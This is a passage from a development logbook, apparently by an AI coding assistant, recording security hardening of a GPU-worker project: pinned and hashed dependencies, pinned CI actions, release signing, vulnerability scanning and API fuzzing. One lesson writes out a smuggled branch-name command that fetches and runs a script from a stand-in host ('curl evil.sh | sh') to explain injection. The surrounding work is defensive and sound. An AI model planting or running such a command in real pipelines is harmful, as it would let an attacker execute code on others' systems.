- **What it doesn't do:** change points, statuses, trust tiers or who audits. Weakly confirmed points stay paid until scoring v2 (your decision) says otherwise. The report holds no prompts or answers, but it names who checked whom, so it is operator-only.
- **Proof.** 12 new tests (638 total with the logbook session's, all passing), using the real API: a rig that confirmed a later-caught rig's work becomes a lead; a caught rig acting as auditor makes the result it confirmed weak; a tie-breaker that sided with a later-caught rig is a lead; rigs that outvoted the cheater are *not* leads; passing an aimed hidden test clears the warning but keeps the lead on the list; revoked leads aren't warned about; the CLI changes nothing in the database; no answers or prompts appear in the report. I then broke the code 11 ways (everyone counted as caught, "weak" meaning any caught partner, no caught-pairs-first order, revoked or caught rigs in the warning, passed tests ignored, a rig paired with itself, outvoted results counted as agreeing, no token check, only the original considered, wrong hidden-test count); two survived the first round (they only show up with three agreeing rigs or a particular ordering), so I added a focused test, and now every one is caught. Not run against a live coordinator: confirmations only happen on AI jobs, which need llama-cli and a model. Software only; nothing here touches the GPUs.
- **Honest limits:** it only starts once one ring member is caught; on a small network almost every rig will be a lead at first (honest rigs agree with a cheater whenever the cheater happened to be honest); and sending the tests is still a manual step.

**What you learned**
1. **Agreement is only as good as who agrees.** "Two rigs got the same answer" proves something only if the two rigs are independent. When one turns out to be a cheater, every "yes" it gave or got loses its value.
2. **Look backwards when you catch someone.** Banks do this with fraud: when one account is caught, they review every account it traded with. Catching one cheater is a lead to the next one.
3. **A lead is not a verdict.** Most rigs on the list will be honest. The fair response is a cheap test everyone honest passes (a hidden known-answer job), not a penalty.
4. **Test the tests.** Breaking the code on purpose showed two gaps in the first set of tests. A test suite you've never seen fail doesn't prove much.

## 2026-11-23 (15:25 UTC): One command to test every rig that agreed with a caught rig (0.5.44)

**Shipped**
- **The gap.** Last session's vouch check lists the rigs that agreed with a rig that was later caught ("leads"), and says the fair next step is a hidden known-answer test aimed at each. But sending them was by hand, one rig at a time, and nothing told you which rigs already had a test on the way. Run it twice and the same rig would get two tests (wasting your private stock and making that rig's tests easier to spot).
- **The vouch check now knows what's waiting (`lead-tests-v1`).** Each lead shows `open_aimed_tests` (hidden tests aimed at it by name that it can still take before their deadline) and `task_types` (the kinds of job it agreed on). A new list, `leads_to_test`, is the unchecked leads with nothing waiting. The health warning adds "N already have one waiting".
- **`python -m app.challenge_pool issue-leads`.** Reads that list from the coordinator and aims **one** test from your private pool at each rig on it, picking a test of a job type the rig actually agreed on (an AI-job lead gets an AI test, not a practice SHA-256 one; `--task` overrides). It goes through the same safe path as `issue`: each test is crossed off before it's sent, put back only if the coordinator clearly refused it, and a test a ledger copy already revealed is retired and another one tried. `--dry-run` shows who would get a test and sends nothing. `--max` (default 10) limits how many rigs per run, most suspicious first. It refuses an older coordinator that can't say what's waiting, stops at the first refusal, and prints only rig names and job ids.
- **Proof.** 656 tests, all passing (18 new). On the way, the tests caught a real bug in my first version: with two leads, both waiting tests were counted against the same rig, so the second run sent another test to the other one. The cause was a database column name clash (the jobs table already has a `worker_id` column, so grouping by my `worker_id` label grouped by the wrong thing). Fixed and kept the test. Then I broke the code 12 ways (expired tests counted, tier tests counted, waiting tests ignored, any task type used, dry run sending, no retry after a retired test, `--max` ignored, guessing on an old coordinator, not stopping, bad task type accepted, health note missing twice); one survived at first (tier tests counted), so I added a direct check, and now all 12 are caught. I also ran it against a real coordinator here: dry run worked, a wrong token was refused with exit 2. It couldn't send to real leads, because leads only come from confirmed AI jobs, which need llama-cli and a model. Software only; nothing here touches the GPUs.
- **Honest limits:** you still run it yourself (nothing is sent automatically); it only matters once the pool has real answers from the pinned model; tier-aimed tests don't count as "waiting" because the rig they land on is picked at hand-out.

**What you learned**
1. **Make the safe thing easy.** A follow-up that takes ten manual commands gets skipped. One command that's safe to run twice gets run.
2. **"Safe to run twice" is a feature you design.** The trick is checking what's already in flight before sending more. Programmers call this *idempotent*: doing it again changes nothing.
3. **Names can collide in surprising places.** In SQL, the label I gave a calculated column had the same name as a real column, and the database picked the real one. The bug only showed up with two rigs, which is why tests with more than one of something matter.
4. **Dry runs build trust.** Seeing exactly who would get a test, before anything is sent, lets you sanity-check a tool you didn't write.

## 2026-11-23 (17:20 UTC): A checker for the live website's headers, redirects and links (0.5.45)

**Why this, why now.** The GPU prototype's software work is done up to what needs the real rig or your decisions, so I took the next website item that needs neither: TASKS.md has had "Verify `_headers` on the live Netlify URL" and "Verify HTTPS, security headers and share card on the live URL" open since the site went live.

**Shipped**
- **`python -m app.site_check static`** (reads files only; CI now runs it whenever a page, `_headers`, `netlify.toml` or `assets/` changes). It checks:
  - `_headers` gives every page the security headers: HSTS for at least 180 days, `nosniff`, a referrer policy that doesn't leak full addresses, a Content-Security-Policy, and framing by other sites blocked;
  - everything each page loads (scripts, styles, images, icons, frames, form targets, and URLs its scripts `fetch()`) is allowed by that CSP. If not, the browser silently blocks it and the page breaks only on the live site;
  - every local link and file exists (with Netlify's pretty URLs, so `/contribute` means `contribute.html`), and nothing links into a folder `netlify.toml` hides (`/docs/`, `/prototype/`, ...);
  - pages with a share card have a title, description, image and `twitter:card`, the image is on this site and exists, and its stated size matches the real file.
- **`python -m app.site_check live --url https://boatsnhoes.meme`** asks the real site, without following redirects: each main page answers 200 with *exactly* the values in `_headers`; `http://` redirects to `https://` on the same host; `www.` redirects to the bare domain; a real file inside each hidden folder answers 404, not 200; and the homepage's share image loads as an image. HTTPS certificates are checked by the request itself. Plain GET requests only, like a browser; it changes nothing.
- **One-click version on GitHub:** a new workflow, **Actions > site-check > Run workflow**, runs the live check and keeps the JSON report. It only appears once this PR is merged into main. No secrets needed.
- **Result on the repo today:** 0 problems, 3 notes: the homepage has no canonical URL (it's your homepage, so I didn't add one; it's in USER_TODO as optional), and the 404 and thanks pages have no share card (fine).
- **Proof.** 37 new tests, 693 total, all passing. The live check runs against a real local web server and against a fake site that I break in specific ways (http not redirecting, redirecting to a look-alike host such as `example.test.evil`, www going elsewhere, a header dropped or changed, a page 404ing, a hidden folder served, a share image that's really HTML, the site unreachable). Then I broke the checker itself 20 ways; 18 were caught at once. The 2 that survived were real test gaps: `*.googleapis.com` also matching `evilgoogleapis.com`, and a www redirect to any site counting as fine. I added a test for each, and now all 20 are caught.
- **Honest limits:** I could **not** run the live check against boatsnhoes.meme: this sandbox's network blocks the site (the run is recorded as "could not connect", not as a pass). So the TASKS items stay open until the workflow runs once. Links to other sites (GitHub) aren't fetched. If Netlify adds its own HSTS header on top of ours, the live check will show the combined value as a mismatch; that would be worth knowing, not a crisis. No site page changed in this session, so there was no layout to check at 390 px.

**What you learned**
1. **Headers are invisible instructions.** Every page comes with a few lines the visitor never sees ("only load scripts from here", "never let another site frame this page"). `_headers` is where you write them; the live check confirms Netlify actually sends them.
2. **A CSP fails quietly.** If the policy forbids something a page uses, the browser just doesn't load it and the page looks broken with no error for the visitor. Checking every page against the policy before deploy catches that early.
3. **Don't follow the redirect when testing the redirect.** To know that `http://` really sends people to `https://`, you have to look at the first answer, not where you end up, so the checker turns redirect-following off.
4. **"Starts with" is a classic security bug.** `https://boatsnhoes.meme.evil.com` starts with `https://boatsnhoes.meme`. Checking for the trailing `/` (`https://boatsnhoes.meme/`) is what makes the match exact.

## 2026-11-23 (18:25 UTC): Every installed package pinned, hash-checked and license-reviewed (0.5.46)

**Why this, why now.** PR #5 had green CI and no conflicts, and the GPU prototype's remaining items need the rig or your decisions. The implementation prompt's security rules still had one open line: "Pin dependencies where practical and review licenses." Until now, `pip install -r requirements.txt` took whatever versions inside a range were newest that day, so two installs a week apart could run different code, and nobody had written down what licenses we ship.

**Shipped**
- **`prototype/requirements.lock`.** All 31 packages the prototype installs (the 8 we ask for plus the 23 they pull in) at one exact version each, with the sha256 fingerprint of every file. Installing with `pip install --require-hashes -r requirements.lock` refuses any file whose fingerprint doesn't match. Made with a **7-day cooldown**: only releases at least a week old, because a hijacked package is usually caught within days of being published.
- **`prototype/licenses.json`.** Each package's license at its locked version, a plain sentence on why it's there, and the allowed list (MIT, MIT-0, BSD, Apache-2.0, ISC, PSF-2.0, MPL-2.0). Everything is permissive; the only MPL-2.0 one is `certifi` (the list of trusted HTTPS certificates), which we use unchanged, so it asks nothing of us.
- **`python -m app.deps_check lock`** (reads files only): every package pinned with `==` and hashed; no line that points pip at another package index, a web address or a local folder; every package in `requirements.txt` is in the lock inside its allowed range; and `licenses.json` matches the lock version for version. A new package or a version bump **fails CI until someone reads its license** and updates the entry.
- **`python -m app.deps_check installed`**: the environment it runs in has exactly the locked versions, and each package's own license metadata says the same thing as our review.
- **CI** now installs from the lock with `--require-hashes` and runs both checks before the tests. The quick start in `prototype/README.md` uses the lock too. I added `packaging` to `requirements.txt` because the checker uses it directly.
- **Proof.**
  - 71 new tests, 764 total, all passing on Python 3.11 (what CI uses) and 3.12 (Ubuntu 24.04's default, likely your rig's), both installed from the lock.
  - I broke the checker 18 ways on purpose (hash not required, `>=` accepted, other indexes allowed, OR read as AND and the reverse, license exceptions accepted, stale or outdated license entries ignored, Windows-only packages required everywhere, wrong versions ignored, files overwritten, duplicates and web addresses allowed, uppercase hashes accepted, ...). All 18 were caught.
  - **The real thing:** I changed one package's fingerprints in a copy of the lock and asked pip to install it. pip stopped with "THESE PACKAGES DO NOT MATCH THE HASHES ... someone may have tampered with them" and installed nothing.
  - A fresh clone, following the quick start word for word, installed from the lock, made a signing key, started the coordinator (`/health` said ok) and made an enrollment code, and left no untracked files behind.
- **Honest limits:** a matching hash proves you got the same files as the day the lock was made, not that those files are safe. No scan for known security holes runs yet (I tried to fetch a scanner on the fly and this sandbox's safety check refused it; turning on Dependabot alerts is an optional one-click item in USER_TODO). The GitHub Actions in CI are pinned by version tag, not by commit (new TASKS item). Updating the lock needs a tool called `uv` (commands at the top of the file). Nothing here touches the GPUs or the website.

**What you learned**
1. **A version range is a promise about the future you can't check.** `fastapi>=0.110,<1` means "whatever's newest that day". A lock file turns that into one exact, repeatable list, so the code you tested is the code you run.
2. **A hash is a fingerprint for a file.** Change one byte of a download and its sha256 is completely different. Writing the fingerprint down in advance means a swapped file is caught *before* it runs, not after.
3. **Waiting a week is a cheap defense.** Most hijacked packages are found and pulled within days. Only accepting releases that have been out for 7 days lets the rest of the world find them first.
4. **Licenses are part of what you ship.** Every package comes with rules. Writing each one down, and making CI fail when a new package arrives unread, means a restrictive license can't sneak in through a dependency of a dependency.

## 2026-11-23 (19:20 UTC): CI's GitHub Actions pinned to exact commits, and a checker that keeps them that way (0.5.47)

**Why this, why now.** PR #5 had green CI and no conflicts, and the GPU prototype's remaining items need the rig or your decisions. Last session added a TASKS item: "Pin the CI workflow's GitHub Actions to commit hashes instead of version tags." It's the same idea as the pinned Python packages, applied to the tools that run our tests.

**Shipped**
- **Both workflows pinned.** `actions/checkout@v4` and `actions/setup-python@v5` are now named by full 40-character commit hash, with `# v4, as of 2026-11-23` / `# v5, ...` on the same line so a person can still read them. **Where the hashes came from:** this repo's own CI log. When GitHub runs a step it writes "Download action repository 'actions/checkout@v4' (SHA:11d5960a...)"; I read those lines from the 18:25 UTC run and used exactly those. So CI now runs the same code it ran today, not whatever the tag points at tomorrow.
- **`persist-credentials: false` on checkout.** By default, checkout leaves the job's GitHub token in `.git/config`, where every later step (including our 800+ tests) could read it. Nothing needs it, so it's gone.
- **One less outside action.** The site-check workflow used `actions/upload-artifact` to keep its report. Instead, the JSON report is now written to the run's **summary page** (you open the run and it's right there). Fewer outside actions = fewer things to trust.
- **`python -m app.workflow_check`** (reads files only; CI runs it, and CI now also runs whenever a workflow file changes). It fails when:
  - a `uses:` names a tag or branch (`@v4`, `@main`), a short or uppercase hash, or a docker image without a `@sha256:` digest;
  - a pinned action has no version comment, or the same action is pinned to two different commits in two workflows;
  - the action's owner isn't on a reviewed list (today only `actions`, GitHub's own; e.g. `tj-actions/...` fails even when pinned);
  - a workflow has no top-level `permissions:`, or asks for any `write` access (top level or per job);
  - it uses the `pull_request_target` or `workflow_run` triggers (both run with this repo's access on code someone else can start);
  - `actions/checkout` doesn't set `persist-credentials: false`;
  - a `run:` script contains `${{ ... }}` (values must go through `env:` instead).
- **Proof.** 61 new tests, **825 total, all passing** (Python 3.11, installed from the lock). The checker passes on both real workflows (22 checks) and failed on the old ones (7 problems: 5 actions pinned only by tag, and 2 checkouts leaving the token behind). Then I broke the checker 16 ways on purpose (accept uppercase or 12-character hashes, miss the YAML `on:` quirk, ignore checkout tokens, ignore `${{ }}` in scripts, allow two hashes, accept any owner starting with "actions", ignore `write-all` or job-level write, skip the missing-permissions check, read only the first comment, accept a version anywhere in the comment, accept docker tags, forget `workflow_run`, skip flow-style `uses`, skip job-level reusable workflows). 15 were caught at once; the "version anywhere in the comment" one survived until I added a `# v4x` test case. Now all 16 are caught.
- `pyyaml` (already in the lock, license already reviewed) is now listed in `requirements.txt`, because the checker uses it directly.
- **Honest limits:** the checker can't prove a hash really is the release its comment says; mine came from GitHub's own log of our CI, which is about as good as it gets without looking at other repositories. Pinned actions don't update themselves; an optional Dependabot file for that is in USER_TODO (it opens pull requests, so it's your call). The site-check workflow's new summary step only runs after merging, when you click Run workflow. Nothing here touches the GPUs or the website.

**What you learned**
1. **A tag is a sticky note; a commit hash is a fingerprint.** `@v4` points wherever the action's owner (or someone who took over their account) moves it. A 40-character hash names one exact version of the code forever.
2. **This attack really happened.** In March 2025 the popular `tj-actions/changed-files` action was hijacked and its tags moved to code that printed secrets into public CI logs. Workflows pinned by hash weren't affected.
3. **Give tools the least access that works.** Our CI only needs to read the code, so its token is read-only and isn't left on disk afterwards. If something in CI ever goes wrong, there's less it can do.
4. **`${{ }}` is copy-paste, not a variable.** GitHub pastes the value into the script *before* it runs, so a branch named `x"; curl evil.sh | sh; "` becomes part of your command. Putting it in `env:` makes it plain data.

## 2026-11-24 (UTC): Checking our pinned packages for known security holes, and the first one it found (0.5.48)

**Why this, why now.** PR #5 had green CI and no merge conflicts (it's waiting on your review, which is the "blocked" GitHub shows). The GPU prototype's open items need the rig or your decisions. The highest unfinished item that needed neither was in Phase 4: "Scan locked packages for known vulnerabilities." Two sessions ago we pinned every package to one exact version; this checks whether any of those exact versions is known to be broken.

**Shipped**
- **`python -m app.vuln_check`.** For each of the 32 locked packages it asks PyPI (the Python package index) about that exact version. PyPI's answer includes the known security problems for it, taken from the OSV database (the same source the popular `pip-audit` tool uses). It only sends package names and versions, and changes nothing.
  - One problem often has 2-3 names (a GitHub `GHSA-...` id, a Python `PYSEC-...` id, a `CVE-...` number). They're merged and shown once, with the version that fixes it.
  - If PyPI can't be reached, doesn't know the version, or answers about something else, that package **fails**. "I couldn't check" is never treated as "clean".
- **`prototype/vuln-exceptions.json`** (empty). If one day a problem can't be fixed right away, a person can accept it for now: which package, which problem, a sentence on why it can't hurt us, the review date and an end date at most 90 days later. On the end date it fails again so it gets looked at.
- **New GitHub workflow `vuln-check`** runs it when the lock changes, **every Monday**, and by hand (Actions > vuln-check > Run workflow). If a Monday run fails, GitHub emails you. It's separate from the main CI so a problem published about an old package doesn't block unrelated work.
- **It found a real one on its first run.** `pytest` 8.4.2 (the tool that runs our tests) has CVE-2025-71176: on a computer shared by several users, another user could mess with pytest's temporary folders. Low risk for us (test-only, one-user CI), but the fix was easy, so I raised it to `pytest` 9.2.0 (released 2026-10-27, so it passes our 7-day waiting rule) and re-made the lock changing only pytest. Second run: 32 of 32 clean.
- **Proof.** 45 new tests, **870 total, all passing** on Python 3.11 (what CI uses) and 3.13, installed from the new lock with hash checking. The dependency, license, workflow, logbook and site checks all still pass. I broke the checker 17 ways on purpose (stop merging duplicate ids, treat "couldn't reach PyPI" as a pass, ignore end dates, accept an answer about the wrong version, allow 1-year exceptions, count withdrawn reports, no retry, follow a redirect to another site, case-sensitive ids, an exception for one package excusing another, ...). 16 were caught at once; one (not escaping odd characters in the web address) slipped past a weak test, so I tightened the test and now it's caught.
- **Honest limits:** it only knows problems someone has found and published, so a pass means "nothing known today", not "safe". It covers the Python packages only, not llama.cpp, the GPU driver or the operating system. The workflow first runs after this is merged.

**What you learned**
1. **Pinning and scanning are two halves.** Pinning makes sure you get the same files every time. Scanning tells you when those same files turn out to have a hole. Without scanning, a pin can keep you on a bad version forever.
2. **A CVE is a public ID for one security problem** (like a case number). The same problem often also gets a GitHub id and a Python id, which is why the tool merges them.
3. **"Couldn't check" must never look like "all clear".** A scanner that quietly passes when the network is down gives you false comfort exactly when you can't see anything.
4. **Exceptions should expire.** "We'll accept this for now" turns into "forever" unless something forces a second look; the 90-day end date is that something.

## 2026-11-24 (UTC): Signed worker releases, so no single person (or stolen key) can push a bad download (0.5.49)

**Why this, why now.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" just means it's waiting for your review). The GPU items need the rig or your decisions. The highest unfinished item that needed neither was in Phase 4 Security: "Signed miner releases with checksums (multi-signer)". It answers SECURITY threat #2 (fake miners: "download the new version here") and #8 (one person's key being enough).

**Shipped**
- **`python -m app.release`** with four commands:
  - `keygen`: each signer makes their own private key once. It's saved readable by them only, never overwrites an old key, and is refused inside any git folder so it can't be committed by accident. It prints one line (the public half) to send you.
  - `make`: takes a clean checkout and writes `release.json`: every file git tracks, with its sha256 fingerprint and size, plus the commit it came from. It also writes a plain `SHA256SUMS` file, so anyone can check the files with the standard `sha256sum -c` command, no special tools. Files git doesn't track (`.env`, keys, databases) are never included.
  - `sign`: each signer adds their signature on their own computer. One signature per person and per key; it won't sign a broken or mixed-up release.
  - `verify`: what a rig runs before starting new worker code. It passes only when **at least 2 different people from your pinned signer list** signed exactly this release, every signature from a listed person is valid, and (with `--root`) every file on disk matches, nothing is a shortcut (symlink), and no extra Python file has been slipped in. `--not-older-than` refuses an old signed version (so nobody can hand a rig an old release with a bug we already fixed).
- **Proof.**
  - 54 new tests, **924 total, all passing** (Python 3.13 here; CI runs 3.11).
  - I broke the tool 20 ways on purpose (allow 1 signer, count one person twice, accept a listed name with someone else's key, drop the signature's purpose label, skip the "signed this exact release" check, compare only file sizes, treat an extra `.py` file as harmless, ignore symlinks, ignore paths outside the folder, ignore the version floor, overwrite releases, allow uncommitted changes, allow keys in git folders, ...). 19 were caught at once. "Ignore symlinks" survived because my only symlink test pointed outside the folder (caught by a different check), so I added a test with a shortcut *inside* the folder. Now all 20 are caught.
  - **Real run on this repo:** I made a release of `prototype/` (93 files), signed it with two throwaway test keys, and `sha256sum -c` agreed with every file. `verify` then said **NOT OK** because the two new files from this session weren't committed yet, which is exactly what it should say about Python files outside the release.
- **Honest limits:** a valid release means enough named people agreed to ship exactly these files. It doesn't prove the code is safe or that a signer's computer was clean. It covers the worker's Python files, not llama.cpp, model files (those already have their own pins) or the operating system. **No real signers exist and nothing has been signed yet:** picking at least 2 people is your call (USER_TODO, "Set up multiple release signers").

**What you learned**
1. **A checksum says "same file"; a signature says "who vouches for it".** A sha256 list alone can be swapped along with the files. A signature over that list ties it to a person's key.
2. **"2 of 3" beats "1 of 1".** If one signer's laptop is stolen, the thief still can't publish a release alone. That's the same idea banks use for vaults with two keys.
3. **The rig must already know who the signers are.** If a download could bring its own signer list, a fake download would bring a fake list. That's why the list is pinned on the rig ahead of time.
4. **Old but genuine can still hurt.** A properly signed old version may contain a bug we fixed later; refusing anything older than a set version stops that "rollback" trick.

## 2026-11-24 (10:20 UTC): An accessibility check for every page, and what it found (0.5.50)

**Why this, why now.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" just means it's waiting for your review). Every GPU item left needs the rig or one of your decisions, and the website rules allow accessibility work that needs no owner call. Nothing checked whether the site works for people using a screen reader, a keyboard instead of a mouse, zoom, or "reduce motion", or whether text is readable against its background.

**Shipped**
- **`python -m app.a11y_check`** (reads files only; CI now runs it on every site change). For each page it reads the HTML and the CSS the page loads and checks:
  - the page says its language, has a title, and lets phones zoom in;
  - every image has a description (`alt`, empty for decoration), and drawings are either hidden from screen readers or labelled;
  - every link and button has words a screen reader can say, and every form field has a label (a grey hint inside the box doesn't count);
  - one main heading, no skipped heading levels, one main area, and a "Skip to content" link first on pages with a menu that really lands in the main area;
  - no duplicate ids, no labels pointing at nothing, no forced keyboard order, nothing reachable by keyboard but hidden from screen readers;
  - **text contrast** of at least 4.5:1 (the common WCAG AA bar) against the background the text really sits on: its own, or a parent's (a card, a button, an inline style), every stop of a colour gradient, see-through colours blended; the keyboard focus ring at least 3:1; a "reduce motion" rule whenever something moves.
  - Colours it can't read are listed as notes, never quietly passed.
- **Your homepage is checked but never failed.** It's your approved design, so its findings are notes; CI stays green.
- **Result: all 4 subpages (/contribute, /reports/, /thanks, 404) pass with nothing to fix.** The homepage has 7 notes, the biggest being white text on the light-orange "Get Started" button (1.8:1). I didn't touch it; the list is in USER_TODO.
- **Second opinion.** I ran axe-core 4.10.2 (the most widely used open-source accessibility engine) in a real Chromium browser at desktop (1440 px) and phone (390 px) widths. Subpages: **0 problems**, including /contribute after pressing "Check this device" (content a script adds, which my file-reading check can't see), and no sideways scrolling. Homepage: it agreed on the heading jump and found one thing mine doesn't check (an `<aside>` inside `<main>`). It also showed why mine is useful: axe doesn't judge text on gradients at all ("needs review"), which is exactly where the homepage button problem is.
- **Proof.**
  - 70 new tests, **994 total, all passing** (Python 3.13, installed from the hash-checked lock). Workflow, site, dependency and license checks all still pass.
  - The first version wrongly flagged three homepage things (text in the orange box judged against the black page; an empty decorative dot; a green label whose inline style was ignored) and missed that the logo link isn't a skip link. I wrote a failing test for each, then fixed the checker.
  - I broke the checker 20 ways on purpose (lower the 4.5 bar, ignore see-through colours, check only the first gradient colour, count hidden text, accept a placeholder as a label, ignore which CSS rule wins, ignore inline styles, treat `>` like any descendant, skip `:hover` colours, fail your homepage, ...). 15 were caught at once; the other 5 slipped past tests that weren't sharp enough, so I added those tests. Now all 20 are caught.
- **Honest limits:** it's a file reader, not a screen reader. It can't judge wording, it compares text a script adds later with the page background, and unusual CSS selectors fall back to that too. A pass means "none of these known problems", not "fully accessible". Nothing on the live site changed.

**What you learned**
1. **Contrast is a number.** It's the brightness of the lighter colour divided by the darker one (with a small offset), from 1:1 (invisible) to 21:1 (black on white). 4.5:1 is the usual minimum for normal text; your white-on-light-orange button is 1.8:1, which is hard to read in sunlight or with weaker eyesight.
2. **A screen reader reads names, not pictures.** A logo link with no text is announced as just "link". An `aria-label="Boats n Hoes home"` gives it words; `alt=""` tells it an image is only decoration.
3. **Keyboard users need a shortcut past the menu.** A hidden "Skip to content" link that appears when you press Tab saves pressing Tab through every menu item on every page.
4. **Two tools beat one.** Each checker had a blind spot the other covered (gradients for axe, script-made content for mine), so running both found more than either alone.

## 2026-11-24 (UTC): A "Stay safe" page, because fakes show up before the real coin does (0.5.51)

**Why this, why now.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" just means it's waiting for your review). Every GPU item left needs the rig or one of your decisions. On the website list, "Rebuild or upload Mine, Tokenomics, Stay Safe pages" was open; Mine and Tokenomics depend on supply and launch choices you haven't made, but Stay Safe doesn't. It answers SECURITY threat #2 (fake sites, fake miners, wallet drainers, fake admins), which is the most likely way someone gets hurt by this project's name before anything exists.

**Shipped**
- **New page `/stay-safe`** (`stay-safe.html`, same orange/black style as /contribute and /reports/):
  - A plain callout: **there is no $BNH coin** (no token, presale, airdrop, wallet, exchange listing, casino or miner download). Anyone selling one is not us.
  - **Six "we will never" rules** people can test any message against: ask for a recovery phrase, DM first, sell early coins, ask you to connect a wallet, send software by DM (or need admin rights / antivirus off), promise money.
  - **Only two official places:** boatsnhoes.meme and the GitHub repo, with the common look-alike tricks (swapped letters, extra words, other endings). Social accounts are listed as **"not announced yet"**; I didn't invent any handles.
  - **How to check a download** once one exists: `sha256sum -c` and the signed-release check from 0.5.49 (at least two named signers, signer list posted first). It says clearly that nothing is released yet.
  - **How to report a fake** (a GitHub issue) and a security hole (an issue *without* details, so it isn't made public), and what to do after a loss (and that "recovery services" charging a fee are a second scam).
- **Linked** from the footers of /contribute and /reports/ and from the contribute FAQ answer about scam DMs. **Your homepage is unchanged.** A tiny new `assets/nav.js` only opens and closes the phone menu.
- **A guard for every subpage:** new tests fail if any subpage (homepage excluded) says things like "to the moon", "100x", "guaranteed", "risk-free", "earn $50", "presale is live" or "claim your", including in the hidden share-card text. They also check the safety page keeps its honest statements, links only to our own site and GitHub, and passes the website and accessibility checkers.
- **Proof.**
  - 31 new tests, **1,025 total, all passing** (one release test only runs once the work is committed, as designed). Website check: 15 pass, 3 notes, no failures. Accessibility check: all 6 pages pass (homepage notes unchanged).
  - In a real Chromium browser at phone (390 px), tablet (768 px) and desktop (1440 px) widths: no sideways scrolling, the phone menu opens and closes, no script errors.
  - I broke things 12 ways on purpose (removed each footer link, slipped in "Presale is live!" and "To the moon", hype in the share-card description, a Telegram link, removed the "no coin" line, an image without alt text, a broken share card, risky code in nav.js, dropped the page from the live check). All were caught, but two only after I sharpened the tests: the "no coin" line also lived in the share-card text, and the FAQ link hid a missing footer link.
- **Honest limits:** a word list can't catch every hype claim, only the common ones; it's a safety net, not an editor. The page is advice, not protection: it only helps people who read it. If you have your own Stay Safe draft, it can replace this one (USER_TODO).

**What you learned**
1. **Scammers move first.** A recognisable name with no real coin yet is the perfect bait: fake presales and "airdrops" can't be compared against anything real, so a page saying "none of this exists" is the comparison.
2. **Rules beat logos.** Logos and screenshots are easy to copy. "We never DM first and never ask for your recovery phrase" can't be faked, because the scam needs to break it.
3. **The recovery phrase is the wallet.** Whoever has those 12 or 24 words owns the money; no real support person ever needs them.
4. **Report security holes quietly.** Posting the details publicly helps attackers before it's fixed; that's why the page asks for an issue with no details (and why turning on GitHub's private reporting is on your list).

## 2026-11-24 (12:30 UTC): Throwing junk at every door of the coordinator, and the five things that broke (0.5.52)

**Why this, why now.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" just means it's waiting for your review). Every GPU item left needs the rig or one of your decisions. "Code audit" was open, and the cheapest useful first step needs nobody's decision: send every API route broken and hostile input and see what crashes. Before strangers can reach the coordinator, it should refuse bad requests politely instead of falling over.

**Shipped (`input-limits-v1`)**
- **A fuzz of every route** (`tests/test_input_limits.py`). With valid operator, submitter and worker logins, each route gets odd path segments (`%00`, `../`, 5,000 letters), odd query values, 11 broken bodies (empty, `null`, `1e999`, cut-off JSON, 3,000 brackets, invalid bytes) and 19 hostile values in each field of a valid example (huge and negative numbers, NUL, newlines, right-to-left marks, 10,000 letters, SQL-looking text, lists, objects): about 1,000 requests. The rule: refusing is fine, crashing (`5xx`) or showing a stack trace is not. A new route or request type without an example makes it fail, so it can't quietly go stale.
- **What it found, and the fixes:**
  1. **No size limit on what you send.** Anyone, no login needed, could send a 1 GB body and the coordinator read all of it into memory before saying "too long". Now anything over **256 KiB** (`MAX_BODY_BYTES`) gets `413 Payload Too Large`: straight away if the request says its size up front (not one byte read), or the moment a request that doesn't say its size passes the limit. The biggest honest request is about 150 KB, so nothing real is affected.
  2. **Nested brackets crashed the request.** `[[[[...` 5,000 deep made Python's JSON reader give up with a `500` and a stack trace in the log. Now anything nested deeper than 32 levels gets `400` before it's read as JSON. Real requests nest at most 2 deep.
  3. **Error messages repeated what you sent.** When a field was wrong, the `422` reply quoted it back: a secret pasted into the wrong box, or a 4 MB string. And `1e999` (which Python reads as infinity) couldn't be written back out, so the error message itself crashed into a `500`. Errors now say only what was wrong and where.
  4. **Numbers too big for the database.** Asking for a reward report "until 2^70" crashed SQLite (`OverflowError`). Dates are now limited to 0 through 2^53 (about 285,000 years from now).
  5. **A worker could claim it started a job before time began.** `started_at = -2^70` was accepted. Now 0 or later.
  - Also: **worker names are plain** (3-80 of letters, digits, `. _ : -`), so a name can't sneak a newline, an invisible character or HTML into logs, reports or pages; **capability lists** are at most 16 short lowercase names.
- **Refused requests still count.** The new check runs inside the request logger and the per-address speed limit, so a flood of oversized requests still gets logged (path and status only, never the body) and still gets slowed down with `429`.
- **Proof.**
  - 38 new tests, **1,063 total, all passing** (Python 3.13, installed from the hash-checked lock; one release test is skipped until the work is committed, as designed).
  - Checked on a real web server (uvicorn), not just the test client: a 1 MB body got `413`, the same 1 MB sent without a size got `413`, 5,000-deep brackets got `400`, `/health` stayed `200`, no stack trace in the log.
  - I switched each fix off on purpose, 13 ways (no up-front size check, no cut-off while reading, off-by-one at the limit, no depth check, counting brackets inside text, echoing input, no error handler, unbounded report dates, negative start times, unlimited capabilities, any worker name...). 11 were caught at once. The other 2 slipped past: the up-front size check (the cut-off while reading covered for it, so I added a test that fails if even one byte is read), and one report date (my break hit `since`, which another check already covers; breaking `until` was caught).
- **Honest limits:** a fuzz only finds what it tries. It checks single requests, not a client that sends one byte a minute (the web server's timeouts handle that) or a flood from thousands of addresses (needs a protected host before going public, threat model #17). It's a first pass of the code audit, not the audit.

**What you learned**
1. **Check the size before you read.** A server that reads the whole request and *then* checks it has already spent the memory. The `Content-Length` header lets it say no first; for requests without one, it counts as it reads and stops at the limit.
2. **Fuzzing is throwing junk on purpose.** Instead of guessing which bad input matters, send lots of kinds to every door and only ask "did anything crash?". It found 5 problems no one had written a test for.
3. **Error messages can leak.** Repeating someone's input back is friendly for debugging, but it can repeat a secret or a huge payload. Saying *where* the problem is ("body → enrollment_code: wrong type") is enough.
4. **Computers have number limits.** Python can handle any size of whole number, but SQLite stops at about 9.2 quintillion (2^63). Passing a bigger one across that border crashes unless something checks first.

## 2026-11-24 (13:20 UTC): Turning the junk test around: a fake coordinator against the worker (0.5.53)

**Why this, why now.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" just means it's waiting for your review). Every GPU item left needs the rig or one of your decisions. Last session threw junk at the coordinator; this session does the same to the **worker**, which matters more for your volunteers: the worker runs on *their* machine, and it talks to whatever answers at the address it was given. A typo, a fake "official coordinator" link, or someone on the same Wi-Fi could be on the other end.

**Shipped (`worker-input-v1`)**
